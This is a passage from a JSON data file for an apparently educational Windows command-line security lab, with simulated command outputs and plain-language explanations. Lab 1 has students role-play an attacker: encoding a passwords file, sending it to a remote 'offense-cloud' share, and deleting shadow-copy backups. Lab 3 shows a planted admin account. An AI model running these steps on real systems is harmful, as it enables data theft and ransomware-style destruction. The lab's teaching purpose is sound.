      "output": "Windows IP Configuration\n\n   Host Name . . . . . . . . . . . . : STUDENT-PC01\n   Primary Dns Suffix  . . . . . . . :\n   Node Type . . . . . . . . . . . . : Hybrid\n   IP Routing Enabled. . . . . . . . : No\n\nEthernet adapter Ethernet:\n\n   Description . . . . . . . . . . . : Intel(R) Ethernet Connection\n   Physical Address. . . . . . . . . : 00-1A-2B-3C-4D-5E\n   DHCP Enabled. . . . . . . . . . . : Yes\n   IPv4 Address. . . . . . . . . . . : 192.168.1.42(Preferred)\n   Subnet Mask . . . . . . . . . . . : 255.255.255.0\n   Default Gateway . . . . . . . . . : 192.168.1.1",
      "title": "Check your computer's address",
      "whatItDoes": "This shows your computer's IP address and the network it's connected to.",
      "role": "Knowing a machine's own IP, DNS and gateway is the first step of mapping a network, for defenders and attackers alike."
     },
     {
      "type": "command",
      "command": "arp -a",
      "output": "Interface: 192.168.1.42 --- 0xb\n  Internet Address      Physical Address      Type\n  192.168.1.1           aa-bb-cc-00-11-22     dynamic\n  192.168.1.10          aa-bb-cc-00-11-45     dynamic\n  192.168.1.23          aa-bb-cc-00-11-9f     dynamic",
      "title": "See other devices nearby",
      "whatItDoes": "This shows other computers that yours has recently talked to on the same network.",
      "role": "The ARP table reveals neighbouring devices, so defenders can spot unknown or fake devices on the LAN."
     },
     {
      "type": "command",
      "command": "netstat -ano",
      "output": "Proto  Local Address        Foreign Address      State        PID\nTCP    192.168.1.42:49721   93.184.216.34:443    ESTABLISHED  4120\nTCP    192.168.1.42:139     0.0.0.0:0            LISTENING    4\nTCP    0.0.0.0:3389         0.0.0.0:0            LISTENING    892",
      "title": "See open connections",
      "whatItDoes": "This shows what your computer is currently connected to, and which program is using each connection.",
      "role": "Open connections show who a PC is talking to; unexpected ones can reveal malware calling home."
     },
     {
      "type": "command",
      "command": "tasklist",
      "output": "Image Name              PID   Session Name   Mem Usage\n========================= ===== ============== ============\nSystem Idle Process        0    Services         8 K\nsvchost.exe               892    Services      12,344 K\nexplorer.exe             4356    Console       55,120 K",
      "title": "See running programs",
      "whatItDoes": "This lists every program currently running on the computer, with its ID number.",
      "role": "A process list helps spot unknown or suspicious programs running on a machine."
     },
     {
      "type": "command",
      "command": "nslookup megacorp.local",
      "output": "Server:  UnKnown\nAddress:  192.168.1.1\n\nName:    megacorp.local\nAddress: 192.168.1.10",
      "title": "Find a website's address",
      "whatItDoes": "This looks up the real address (IP) behind a name like megacorp.local.",
      "role": "DNS lookups show where a name points; attackers use them to map targets, defenders to verify them."
     },
     {
      "type": "command",
      "command": "netsh wlan show profiles",
      "output": "Profiles on interface Wi-Fi:\n\nGroup policy profiles (read only)\n----------------------------------\n    (none)\n\nUser profiles\n--------------\n    All User Profile     : HomeNetwork\n    All User Profile     : CoffeeShop-Guest",
      "title": "See saved Wi-Fi networks",
      "whatItDoes": "This lists every Wi-Fi network this computer has connected to before.",
      "role": "Saved Wi-Fi profiles show which networks a PC trusts, a risk if an attacker copies one."
     },
     {
      "type": "command",
      "command": "whoami /priv",
      "output": "PRIVILEGES INFORMATION\n----------------------\nPrivilege Name                Description                       State\n============================= ================================= ========\nSeShutdownPrivilege           Shut down the system              Disabled\nSeChangeNotifyPrivilege       Bypass traverse checking           Enabled\nSeUndockPrivilege             Remove computer from docking st.  Disabled",
      "title": "Check your own permissions",
      "whatItDoes": "This shows what special powers your current user account has on this computer.",
      "role": "Listing your privileges shows how much damage a stolen account could do (least privilege)."
     },
     {
      "type": "info",
      "instruction": "Nice work! Now let's switch roles. Act like an attacker and go after the <b>My Files</b> folder, using the same terminal."
     },
     {
      "type": "command",
      "command": "dir \"Desktop\\My Files\"",
      "output": " Volume in drive C has no label.\n Directory of C:\\Users\\Student\\Desktop\\My Files\n\n09/03/2026  09:12 AM             2,048 Passwords_Backup.txt\n02/02/2026  04:47 PM            49,152 Resume_JohnDoe.docx\n11/30/2025  08:03 AM             6,144 Old_Notes.txt\n               3 File(s)         57,344 bytes",
      "title": "Look inside the folder",
      "whatItDoes": "This shows every file inside the <b>My Files</b> folder.",
      "effect": "compromise-myfiles",
      "role": "Listing a folder is basic reconnaissance: it shows what data is stored there."
     },
     {
      "type": "command",
      "command": "cd \"Desktop\\My Files\"",
      "output": "",
      "title": "Step into the folder",
      "whatItDoes": "This moves you inside the <b>My Files</b> folder, so the next commands work on it directly.",
      "effect": "open-myfiles",
      "role": "Moving into a folder is how both testers and attackers navigate to the data they want."
     },
     {
      "type": "command",
      "command": "dir /a",
      "output": " Directory of C:\\Users\\Student\\Desktop\\My Files\n\n09/03/2026  09:12 AM             2,048 Passwords_Backup.txt\n02/02/2026  04:47 PM            49,152 Resume_JohnDoe.docx\n11/30/2025  08:03 AM             6,144 Old_Notes.txt\n09/01/2026  07:40 AM               512 ~cache.tmp          [Hidden]\n               4 File(s)         57,856 bytes",
      "title": "Look for hidden files",
      "whatItDoes": "This also shows files that are normally hidden from view.",
      "role": "Hidden files can hold sensitive or malicious data, so security checks always look for them."
     },
     {
      "type": "command",
      "command": "attrib -h -r -s Passwords_Backup.txt",
      "output": "",
      "title": "Unlock the file",
      "whatItDoes": "This removes the file's hidden, read-only, and protected settings so it can be changed.",
      "role": "Changing file attributes shows how attackers unlock protected files, and why access rights matter."
     },
     {
      "type": "command",
      "command": "ren Passwords_Backup.txt Passwords_Backup.dat",
      "output": "",
      "title": "Rename the file",
      "whatItDoes": "This changes the file's name and extension, so it looks different.",
      "role": "Renaming files is a common way to hide data or disguise malware, so file names alone are not proof."
     },
     {
      "type": "command",
      "command": "certutil -encode Passwords_Backup.dat Passwords_Backup.enc",
      "output": "Input Length = 2048\nOutput Length = 2840\nCertUtil: -encode command completed successfully.",
      "title": "Scramble the file",
      "whatItDoes": "This turns the file into a jumbled version that's harder to read. It can still be un-scrambled easily — it is not the same as strong, real encryption.",
      "role": "Encoding data hides it from simple scans; attackers use it to sneak data out, defenders learn to detect it."
     },
     {
      "type": "command",
      "command": "del Passwords_Backup.dat",
      "output": "",
      "title": "Delete the old copy",
      "whatItDoes": "This removes the readable copy, so only the scrambled version is left.",
      "role": "Deleting the original copy is how attackers cover their tracks after taking data."
     },
     {
      "type": "command",
      "command": "net use Z: \\\\offense-cloud\\dropzone",
      "output": "The command completed successfully.",
      "title": "Connect to an outside drive",
      "whatItDoes": "This connects your computer to a remote storage location, shown here as drive <b>Z</b>.",
      "role": "A connection to an outside drive is how data leaves a network (exfiltration), so it must be monitored."
     },
     {
      "type": "command",
      "command": "move Passwords_Backup.enc Z:\\",
      "output": "        1 file(s) moved.",
      "title": "Send the file out",
      "whatItDoes": "This moves the scrambled file from this computer onto the outside drive.",
      "role": "Moving a file to an external place is the exfiltration step that data-loss prevention tools try to block."
     },
     {
      "type": "command",
      "command": "vssadmin delete shadows /all /quiet",
      "output": "vssadmin 1.1 - Volume Shadow Copy Service administrative command-line tool\n(C) Microsoft Corporation. All rights reserved.\n\nSuccessfully deleted 3 shadow copies.",
      "title": "Delete the backup copies",
      "whatItDoes": "This removes Windows' built-in backup snapshots, so the file can't easily be restored.",
      "role": "Deleting backups stops victims from recovering, a typical ransomware move that defenders must prevent."
     }
    ],
    "outro": "<b>Great work — lab complete!</b><br><br>First, you looked around a computer and its network (recon).<br><br>Then, you acted like an attacker: you found a folder, changed and scrambled a file, sent it to an outside drive, and deleted the backup copies.<br><br>Only ever try commands like these on a computer or network you own, or have clear permission to test."
   },
   {
    "id": "CMDLAB-02",
    "number": 2,
    "title": "CYBER CMD LAB-2: Check for Malware",
    "topic": "Check for Malware",
    "info": "Learn the defender's malware sweep: list running programs and services, check scheduled tasks and auto-starts, fingerprint a file, and verify Windows' own files are untouched.",
    "steps": [
     {
      "type": "command",
      "command": "tasklist /svc",
      "output": "Image Name              PID    Services\n======================= ====== =============================\nSystem                     4    N/A\nsvchost.exe              892    Dhcp, Dnscache\nexplorer.exe            4356    N/A\nupdater_x86.exe         5120    N/A",
      "title": "See programs and their services",
      "whatItDoes": "This lists running programs along with the background services each one runs. An unfamiliar name is worth a closer look.",
      "role": "Linking programs to their services shows which running programs are legitimate and which are not."
     },
     {
      "type": "command",
      "command": "schtasks /query /fo LIST",
      "output": "Folder: \\\nHostName:      STUDENT-PC01\nTaskName:      \\Microsoft\\Windows\\UpdateOrchestrator\nNext Run Time: 9/26/2026 3:00:00 AM\nStatus:        Ready\n\nTaskName:      \\SystemCheck\nNext Run Time: 9/26/2026 3:15:00 AM\nStatus:        Ready",
      "title": "See scheduled tasks",
      "whatItDoes": "This shows jobs set to run automatically. Malware often hides here so it starts again after a reboot.",
      "role": "Scheduled tasks are a favourite hiding place for malware that wants to restart itself."
     },
     {
      "type": "command",
      "command": "wmic startup get caption,command",
      "output": "Caption            Command\nOneDrive           C:\\Users\\Student\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\nSecurity Health    C:\\Windows\\System32\\SecurityHealthSystray.exe\nsyshelper          C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe",
      "title": "See what starts automatically",
      "whatItDoes": "This lists programs that launch when the computer turns on. An unknown entry in a user folder is a red flag.",
      "role": "Startup entries show what runs at boot, where malware often plants itself to survive restarts."
     },
     {
      "type": "command",
      "command": "certutil -hashfile Wireshark-4.2.5-x64.exe SHA256",
      "output": "SHA256 hash of Wireshark-4.2.5-x64.exe:\na3f5c9d2b17e46f08c9a2b4d6e8f1027c3b5a7d9e1f2038475869abcdef01234\nCertUtil: -hashfile command completed successfully.",
      "title": "Get a file's fingerprint",
      "whatItDoes": "This creates a unique fingerprint (hash) for a file. You can compare it against known-good or known-bad lists to check whether a file is safe.",
      "role": "A file hash is a fingerprint: if it changes, the file was altered or is not the original."
     },
     {
      "type": "command",
      "command": "sfc /verifyonly",
      "output": "Beginning system scan.  This process will take some time.\n\nBeginning verification phase of system scan.\nVerification 100% complete.\n\nWindows Resource Protection did not find any integrity violations.",
      "title": "Check for tampered system files",
      "whatItDoes": "This checks Windows' own files to see whether any have been changed or damaged, which can be a sign of infection.",
      "role": "Checking system files finds tampering by malware that replaces or damages Windows files."
     },
     {
      "type": "command",
      "command": "net start",
      "output": "These Windows services are started:\n\n   Application Information\n   Base Filtering Engine\n   DHCP Client\n   Windows Defender Firewall\n\nThe command completed successfully.",
      "title": "See running background services",
      "whatItDoes": "This lists the background services running now. Confirming key security services (like the firewall) are on is part of a health check.",
      "role": "Listing running services helps find unwanted or fake services working in the background."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You practiced the checks defenders use to spot malware: reviewing running programs and services, scheduled tasks, auto-start entries, file fingerprints, and system-file integrity.<br><br>These commands only read information — they don't change anything — so they're safe to run on your own machine any time."
   },
   {
    "id": "CMDLAB-03",
    "number": 3,
    "title": "CYBER CMD LAB-3: Social Engineering Signs",
    "topic": "Social Engineering Signs",
    "info": "Social engineering targets people, not machines. Practice spotting the traces it leaves behind — surprise accounts, unfamiliar logins, and sneaky group changes.",
    "steps": [
     {
      "type": "command",
      "command": "net user",
      "output": "User accounts for \\\\STUDENT-PC01\n\n-------------------------------------------------------------------------------\nAdministrator            DefaultAccount           Guest\nStudent                  helpdesk_temp\nThe command completed successfully.",
      "title": "See all accounts on the computer",
      "whatItDoes": "This lists every account. After a social-engineering attack, an extra account like \"helpdesk_temp\" may have been added by someone pretending to be support.",
      "role": "Listing accounts finds unknown or unused users, which are easy entry points for attackers."
     },
     {
      "type": "command",
      "command": "query user",
      "output": " USERNAME       SESSIONNAME   ID  STATE   IDLE TIME  LOGON TIME\n>student        console        1  Active  none       9/26/2026 8:02 AM\n helpdesk_temp  rdp-tcp#2      2  Active  .          9/26/2026 8:47 AM",
      "title": "See who is logged in now",
      "whatItDoes": "This shows who is currently signed in. A remote session you don't recognize can mean someone talked their way in.",
      "role": "Seeing who is logged in now reveals unauthorised or forgotten sessions."
     },
     {
      "type": "command",
      "command": "doskey /history",
      "output": "whoami\nnet user helpdesk_temp Passw0rd! /add\nnet localgroup administrators helpdesk_temp /add\ncls",
      "title": "See recently typed commands",
      "whatItDoes": "This shows commands typed earlier in this window. It can reveal what a person who \"borrowed\" the computer actually did.",
      "role": "Command history shows what was typed before, useful evidence when investigating suspicious activity."
     },
     {
      "type": "command",
      "command": "wmic useraccount get name,disabled",
      "output": "Name              Disabled\nAdministrator     TRUE\nDefaultAccount    TRUE\nGuest             TRUE\nStudent           FALSE\nhelpdesk_temp     FALSE",
      "title": "See which accounts are active",
      "whatItDoes": "This shows each account and whether it is turned off. A new, active account that nobody set up on purpose is suspicious.",
      "role": "Checking which accounts are enabled helps close accounts nobody needs."
     },
     {
      "type": "command",
      "command": "whoami /groups",
      "output": "GROUP INFORMATION\n-----------------\nGroup Name                             Type\n====================================== ================\nEveryone                               Well-known group\nBUILTIN\\Users                          Alias\nBUILTIN\\Administrators                 Alias",
      "title": "See what groups your account is in",
      "whatItDoes": "This shows the groups your account belongs to, which decide what you can do. Attackers try to trick users into adding accounts to powerful groups.",
      "role": "Group membership shows how much power an account has, which attackers try to increase."
     },
     {
      "type": "command",
      "command": "net localgroup guests",
      "output": "Alias name     guests\nComment        Guests have the same access as members of the Users group\n\nMembers\n-------------------------------------------------------------------------------\nGuest\nThe command completed successfully.",
      "title": "Check the Guests group",
      "whatItDoes": "This shows who is in the low-privilege Guests group. Reviewing group membership helps you spot accounts that were quietly added.",
      "role": "The Guests group should be empty or restricted, since guest access is a common weak spot."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You saw the traces a social-engineering attack can leave behind: surprise accounts, unfamiliar logins, and risky group changes.<br><br>The best defense is people: always verify who you're really talking to before granting access or running commands for someone."
   },
   {
    "id": "CMDLAB-04",
    "number": 4,
    "title": "CYBER CMD LAB-4: Authorization & Access",
    "topic": "Authorization & Access",
    "info": "Authorization is about what an account is allowed to do. Inspect group membership, folder permissions, admin lists and applied policies.",
    "steps": [
     {
      "type": "command",
      "command": "whoami /all",
      "output": "USER INFORMATION\n----------------\nUser Name             SID\n===================== ==============================================\nstudent-pc01\\student  S-1-5-21-1004336348-1177238915-682003330-1001\n\nGROUP INFORMATION\n-----------------\nBUILTIN\\Users                    Mandatory group, Enabled\nBUILTIN\\Administrators           Group used for deny only",
      "title": "See everything about your access",
      "whatItDoes": "This shows your account name, ID, groups, and permissions all together — a full picture of what you are allowed to do.",
      "role": "Authorization means what you may do; this shows all your rights and groups in one view."
     },
     {
      "type": "command",
      "command": "icacls \"Desktop\"",
      "output": "Desktop NT AUTHORITY\\SYSTEM:(F)\n        BUILTIN\\Administrators:(F)\n        STUDENT-PC01\\Student:(M)\n\nSuccessfully processed 1 files; Failed processing 0 files",
      "title": "See who can use a folder",
      "whatItDoes": "This shows the access list for a folder: (F) means full control, (M) means modify. It tells you exactly who is allowed to do what.",
      "role": "Folder permissions (ACLs) decide who can read or change data, the core of access control."
     },
     {
      "type": "command",
      "command": "net localgroup",
      "output": "Aliases for \\\\STUDENT-PC01\n\n-------------------------------------------------------------------------------\n*Administrators\n*Guests\n*Remote Desktop Users\n*Users\nThe command completed successfully.",
      "title": "See all permission groups",
      "whatItDoes": "This lists every permission group on the computer. Each group grants a different level of access.",
      "role": "Listing groups shows how permissions are bundled, which is the basis of role-based access."
     },
     {
      "type": "command",
      "command": "net localgroup administrators",
      "output": "Alias name     administrators\nComment        Administrators have complete and unrestricted access\n\nMembers\n-------------------------------------------------------------------------------\nAdministrator\nStudent\nThe command completed successfully.",
      "title": "See who has admin rights",
      "whatItDoes": "This shows who has full control of the computer. Keeping this list short is a key security practice (least privilege).",
      "role": "Administrators have full control, so this list should be as short as possible."
     },
     {
      "type": "command",
      "command": "gpresult /r",
      "output": "RSOP data for STUDENT-PC01\\Student on STUDENT-PC01 : Logging Mode\n------------------------------------------------------------------\n\nUSER SETTINGS\n    CN=Student,CN=Users,DC=megacorp,DC=local\n    Applied Group Policy Objects\n        Password Policy\n        Desktop Lockdown",
      "title": "See the rules applied to you",
      "whatItDoes": "This shows the policies your organization applies to your account, such as password rules or restrictions.",
      "role": "Group Policy results show which security rules are enforced on this PC and this user."
     },
     {
      "type": "command",
      "command": "runas /user:Administrator whoami",
      "output": "Enter the password for Administrator:\nAttempting to start whoami as user \"STUDENT-PC01\\Administrator\" ...\nRUNAS ERROR: Unable to run - whoami\n1326: The user name or password is incorrect.",
      "title": "Try running as another user",
      "whatItDoes": "This tries to run a command as a different, more powerful account. Without the right password it fails — which is authorization working as intended.",
      "role": "Running as another user shows why privileged accounts need strong passwords and monitoring."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You explored authorization — what an account is allowed to do. You checked group membership, folder permissions, admin lists, and applied policies.<br><br>Key idea: give each account the least access it needs to do its job (least privilege)."
   },
   {
    "id": "CMDLAB-05",
    "number": 5,
    "title": "CYBER CMD LAB-5: Authentication & Logins",
    "topic": "Authentication & Logins",
    "info": "Authentication is about proving who you are. Explore account IDs, password rules, saved credentials and login tickets.",
    "steps": [
     {
      "type": "command",
      "command": "whoami /user",
      "output": "USER INFORMATION\n----------------\nUser Name             SID\n===================== ==============================================\nstudent-pc01\\student  S-1-5-21-1004336348-1177238915-682003330-1001",
      "title": "See your account's unique ID",
      "whatItDoes": "This shows your account's name and its unique ID (SID). The computer uses this ID to know exactly who you are.",
      "role": "Every account has a unique security ID (SID); permissions attach to it, not to the name."
     },
     {
      "type": "command",
      "command": "net user Student",
      "output": "User name                    Student\nFull Name                    Student User\nAccount active               Yes\nPassword last set            9/1/2026 8:15:00 AM\nPassword expires             11/30/2026 8:15:00 AM\nLast logon                   9/26/2026 8:02:11 AM\nThe command completed successfully.",
      "title": "See your account details",
      "whatItDoes": "This shows details about an account, including when the password was last set and the last time it signed in.",
      "role": "Account details show password age, expiry and group membership, key facts in an authentication audit."
     },
     {
      "type": "command",
      "command": "net accounts",
      "output": "Force user logoff how long after time expires?:       Never\nMinimum password age (days):                          0\nMaximum password age (days):                          90\nMinimum password length:                              8\nLength of password history maintained:                5\nLockout threshold:                                    5\nThe command completed successfully.",
      "title": "See the password rules",
      "whatItDoes": "This shows the sign-in rules: how long passwords last, how long they must be, and how many wrong tries lock the account.",
      "role": "Password rules (length, age, lockout) decide how hard accounts are to guess."
     },
     {
      "type": "command",
      "command": "cmdkey /list",
      "output": "Currently stored credentials:\n\n    Target: Domain:target=megacorp.local\n    Type: Domain Password\n    User: MEGACORP\\student\n\n    Target: LegacyGeneric:target=fileserver\n    Type: Generic\n    User: backup_svc",
      "title": "See saved sign-in details",
      "whatItDoes": "This lists logins the computer has saved so you don't retype them. Saved credentials are convenient but can be misused if a device is stolen.",
      "role": "Saved credentials can be stolen if they are stored carelessly, so they must be reviewed."
     },
     {
      "type": "command",
      "command": "klist",
      "output": "Current LogonId is 0:0x3e7fa\n\nCached Tickets: (2)\n\n#0>  Client: student @ MEGACORP.LOCAL\n     Server: krbtgt/MEGACORP.LOCAL\n     KerbTicket Encryption Type: AES-256\n     Start Time: 9/26/2026 8:02:30\n     End Time:   9/26/2026 18:02:30",
      "title": "See your active login tickets",
      "whatItDoes": "This shows the tickets that prove you already signed in, so you can reach network resources without logging in again each time.",
      "role": "Kerberos tickets prove a login; stolen tickets let attackers pass as a user."
     },
     {
      "type": "command",
      "command": "query session",
      "output": " SESSIONNAME    USERNAME     ID  STATE   TYPE        DEVICE\n>console        student       1  Active\n rdp-tcp                   65536  Listen\n services                      0  Disc",
      "title": "See active login sessions",
      "whatItDoes": "This shows the sign-in sessions on the computer. Checking sessions helps confirm only expected people are connected.",
      "role": "Listing sessions shows who is signed in, so forgotten or unexpected logins can be ended."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You explored authentication — how the computer proves who you are. You looked at account IDs, password rules, saved credentials, and login tickets.<br><br>Strong, unique passwords and multi-factor sign-in make these checks much harder to fake."
   },
   {
    "id": "CMDLAB-06",
    "number": 6,
    "title": "CYBER CMD LAB-6: Network Safety",
    "topic": "Network Safety",
    "info": "Check that your network's front door is locked: firewall state, connectivity to the router, adapter info and Wi-Fi security.",
    "steps": [
     {
      "type": "command",
      "command": "netsh advfirewall show allprofiles",
      "output": "Domain Profile Settings:\n----------------------------------------------------------------------\nState                                 ON\nFirewall Policy                       BlockInbound,AllowOutbound\n\nPrivate Profile Settings:\n----------------------------------------------------------------------\nState                                 ON\n\nPublic Profile Settings:\n----------------------------------------------------------------------\nState                                 ON",
      "title": "Check the firewall",
      "whatItDoes": "This shows whether the Windows firewall is turned on for each type of network. \"ON\" everywhere is what you want.",
      "role": "A firewall that is on for every network profile is the first barrier against attacks."
     },
     {
      "type": "command",
      "command": "getmac",
      "output": "Physical Address    Transport Name\n=================== ==========================================================\n00-1A-2B-3C-4D-5E   \\Device\\Tcpip_{9F2C-A1B2}\n02-AC-13-90-7B-11   Media disconnected",
      "title": "See hardware addresses",
      "whatItDoes": "This shows the unique hardware address of each network adapter in the computer.",
      "role": "A MAC address identifies hardware on the LAN; defenders use it to track or block devices."
     },
     {
      "type": "command",
      "command": "ping 192.168.1.1",
      "output": "Pinging 192.168.1.1 with 32 bytes of data:\nReply from 192.168.1.1: bytes=32 time=1ms TTL=64\nReply from 192.168.1.1: bytes=32 time=1ms TTL=64\n\nPing statistics for 192.168.1.1:\n    Packets: Sent = 2, Received = 2, Lost = 0 (0% loss)",
      "title": "Test the connection to the router",
      "whatItDoes": "This checks whether your computer can reach the router and how quickly the reply comes back.",
      "role": "Ping tests whether a device is reachable, the first step of troubleshooting and of scanning."
     },
     {
      "type": "command",
      "command": "tracert 192.168.1.1",
      "output": "Tracing route to 192.168.1.1 over a maximum of 30 hops\n\n  1    <1 ms    <1 ms    <1 ms  192.168.1.1\n\nTrace complete.",
      "title": "Trace the path to the router",
      "whatItDoes": "This shows each step (hop) your data takes to reach a destination. Unexpected hops can reveal traffic being redirected.",
      "role": "Tracing the route shows each hop, so defenders can find where traffic is blocked or diverted."
     },
     {
      "type": "command",
      "command": "netsh wlan show interfaces",
      "output": "There is 1 interface on the system:\n\n    Name                   : Wi-Fi\n    State                  : connected\n    SSID                   : HomeNetwork\n    Signal                 : 92%\n    Authentication         : WPA2-Personal",
      "title": "See current Wi-Fi details",
      "whatItDoes": "This shows details of your current Wi-Fi connection, including how it is secured (WPA2/WPA3 is good; open networks are risky).",
      "role": "Wi-Fi details (security type, signal) show whether the connection is encrypted."
     },
     {
      "type": "command",
      "command": "netstat -rn",
      "output": "IPv4 Route Table\n===========================================================================\nNetwork Destination        Netmask          Gateway       Interface  Metric\n          0.0.0.0          0.0.0.0      192.168.1.1   192.168.1.42     35\n      192.168.1.0    255.255.255.0         On-link    192.168.1.42    291\n===========================================================================",
      "title": "See the routing table",
      "whatItDoes": "This shows the map your computer uses to decide where to send network traffic.",
      "role": "The routing table shows where traffic goes; a changed route can mean traffic is being redirected."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You checked the basics of network safety: firewall status, hardware addresses, connectivity to the router, and how your Wi-Fi is secured.<br><br>A firewall that's on and a WPA2/WPA3 network are two simple wins for staying safe."
   },
   {
    "id": "CMDLAB-07",
    "number": 7,
    "title": "CYBER CMD LAB-7: System Health & Backup",
    "topic": "System Health & Backup",
    "info": "A quick system health check-up: version, disk space, disk errors and drivers — the basics that keep a machine secure and stable.",
    "steps": [
     {
      "type": "command",
      "command": "systeminfo",
      "output": "Host Name:                 STUDENT-PC01\nOS Name:                   Microsoft Windows 11 Pro\nOS Version:                10.0.22631 N/A Build 22631\nSystem Manufacturer:       Contoso Inc.\nTotal Physical Memory:     16,301 MB",
      "title": "See a system overview",
      "whatItDoes": "This gives a summary of the computer: its name, Windows version, and memory. Handy for checking updates and support.",
      "role": "A system overview (OS version, patches) shows whether the PC is up to date and secure."
     },
     {
      "type": "command",
      "command": "ver",
      "output": "Microsoft Windows [Version 10.0.22631.4460]",
      "title": "See the Windows version",
      "whatItDoes": "This prints the exact Windows version. Old versions may be missing important security fixes.",
      "role": "The Windows version tells you which security updates and known flaws apply."
     },
     {
      "type": "command",
      "command": "vol C:",
      "output": " Volume in drive C has no label.\n Volume Serial Number is 9C4F-1A2B",
      "title": "See the drive's label and serial",
      "whatItDoes": "This shows the name and serial number of a drive.",
      "role": "A drive's label and serial number identify the disk, useful when tracking evidence or devices."
     },
     {
      "type": "command",
      "command": "fsutil volume diskfree C:",
      "output": "Total free bytes         :  128,394,821,632 (119.5 GB)\nTotal bytes              :  510,838,833,152 (475.7 GB)\nTotal quota free bytes   :  128,394,821,632 (119.5 GB)",
      "title": "See free disk space",
      "whatItDoes": "This shows how much space is free on a drive. Low space can stop backups and updates from working.",
      "role": "Free space matters for logs and backups; a full disk can stop security tools working."
     },
     {
      "type": "command",
      "command": "chkdsk C: /scan",
      "output": "The type of the file system is NTFS.\n\nStage 1: Examining basic file system structure ...\n  Progress: 100% done.\nWindows has scanned the file system and found no problems.\nNo further action is required.",
      "title": "Check the disk for errors",
      "whatItDoes": "This checks the drive for errors without changing anything. Regular checks help catch problems early.",
      "role": "Finding disk errors early protects data integrity and backups."
     },
     {
      "type": "command",
      "command": "driverquery",
      "output": "Module Name  Display Name           Driver Type   Link Date\n============ ====================== ============= ======================\ndisk         Disk Driver            Kernel        6/12/2026 3:22:10 AM\ntcpip        TCP/IP Protocol Driver Kernel        6/12/2026 3:22:10 AM\nWdf01000     Kernel Mode Driver Fw  Kernel        6/12/2026 3:22:10 AM",
      "title": "List installed drivers",
      "whatItDoes": "This lists the drivers that let Windows talk to hardware. Unknown or outdated drivers can be a security risk.",
      "role": "Outdated or unknown drivers can contain flaws that attackers use, so they are checked and updated."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You ran a quick system health check: version info, disk space, disk errors, and installed drivers.<br><br>Keeping Windows updated and disks healthy prevents many security and reliability problems."
   },
   {
    "id": "CMDLAB-08",
    "number": 8,
    "title": "CYBER CMD LAB-8: Data Protection",
    "topic": "Data Protection",
    "info": "Protect the data itself: drive and file encryption, safe backup previews, available backups, and securely wiping deleted files.",
    "steps": [
     {
      "type": "command",
      "command": "manage-bde -status C:",
      "output": "BitLocker Drive Encryption: Volume C: [OS]\n    Size:                 475.71 GB\n    BitLocker Version:    2.0\n    Conversion Status:    Fully Encrypted\n    Encryption Method:    XTS-AES 128\n    Protection Status:    Protection On",
      "title": "Check drive encryption",
      "whatItDoes": "This shows whether the drive is scrambled (encrypted) so its data can't be read if the computer is lost or stolen. \"Protection On\" is good.",
      "role": "Disk encryption protects data if a laptop is lost or stolen."
     },
     {
      "type": "command",
      "command": "cipher \"Desktop\\Documents\"",
      "output": " Listing C:\\Users\\Student\\Desktop\\Documents\\\n New files added to this directory will not be encrypted.\n\nU Employee_Handbook.docx\nU Q3_Budget_Report.xlsx\nE VPN_Setup_Guide.pdf",
      "title": "See which files are encrypted",
      "whatItDoes": "This shows which files are encrypted (E) and which are not (U). Sensitive files are safer when encrypted.",
      "role": "Encrypted files stay unreadable to anyone without the key."
     },
     {
      "type": "command",
      "command": "robocopy \"Desktop\\Documents\" \"Desktop\\Backup\" /e /l",
      "output": "-------------------------------------------------------------------------------\n   ROBOCOPY     ::     Robust File Copy for Windows\n-------------------------------------------------------------------------------\n\n  Source : C:\\Users\\Student\\Desktop\\Documents\\\n    Dest : C:\\Users\\Student\\Desktop\\Backup\\\n\n    New File          Employee_Handbook.docx\n    New File          Q3_Budget_Report.xlsx\n    New File          VPN_Setup_Guide.pdf\n\n               (Listing only - no files were copied)",
      "title": "Preview a backup (no changes)",
      "whatItDoes": "This previews a backup: with the /l switch it only lists what would be copied, without changing anything. Good for planning a safe backup.",
      "role": "A trial backup run checks that important files are covered without changing anything."
     },
     {
      "type": "command",
      "command": "wbadmin get versions",
      "output": "wbadmin 1.0 - Backup command-line tool\n(C) Microsoft Corporation. All rights reserved.\n\nBackup time: 9/20/2026 2:00 AM\nBackup target: Network Share labeled \\\\backup-srv\\vault\nVersion identifier: 09/20/2026-02:00\nCan recover: Volume(s), File(s), Folder(s)",
      "title": "See available system backups",
      "whatItDoes": "This lists the backups you can restore from. Knowing you have recent backups is the best defense against data loss and ransomware.",
      "role": "System backups let you recover after ransomware or a failure."
     },
     {
      "type": "command",
      "command": "cipher /w:\"Desktop\\Temp\"",
      "output": "To remove as much data as possible, please close all other applications.\n\nWriting 0x00\n...........\nWriting 0xFF\n...........\nWriting Random Numbers\n...........",
      "title": "Securely wipe leftover deleted data",
      "whatItDoes": "This overwrites the empty space on a drive so files you deleted earlier can't be recovered. Useful before giving a computer away.",
      "role": "Wiping free space removes traces of deleted data so it cannot be recovered by others."
     },
     {
      "type": "command",
      "command": "fsutil dirty query C:",
      "output": "Volume C: is NOT Dirty",
      "title": "Check the drive's health flag",
      "whatItDoes": "This checks whether a drive is flagged as needing a repair scan. \"NOT Dirty\" means the drive is healthy.",
      "role": "A drive health flag warns about corruption that could threaten data availability."
     }
    ],
    "outro": "<b>Lab complete!</b><br><br>You explored data protection: drive encryption, file encryption status, safe backup previews, available backups, and securely wiping deleted data.<br><br>Encryption plus good backups is the strongest protection against theft and ransomware."
   },
   {
    "id": "CMDLAB-09",
    "number": 9,
    "title": "CYBER CMD LAB-9: Incident Response Triage",
    "topic": "Incident Response: Contain a Hacked PC",
    "info": "An alert says this PC is talking to a stranger. Act as the first responder: confirm the machine, find the bad process, cut the connection, remove the rogue account and write it all in the log.",
    "folders": {
     "downloads": {
      "files": [
       {
        "name": "TeamViewer_Setup.exe",
        "type": "exe",
        "size": "2.8 MB",
        "date": "8/30/2026 1:18 PM"
       },
       {
        "name": "Free_Game_Crack.exe",
        "type": "exe",
        "size": "1.5 MB",
        "date": "9/25/2026 11:41 PM"
       },
       {
        "name": "Invoice_0932.pdf",
        "type": "pdf",
        "size": "112 KB",
        "date": "9/1/2026 4:20 PM"
       }
      ]
     }
    },
    "steps": [
     {
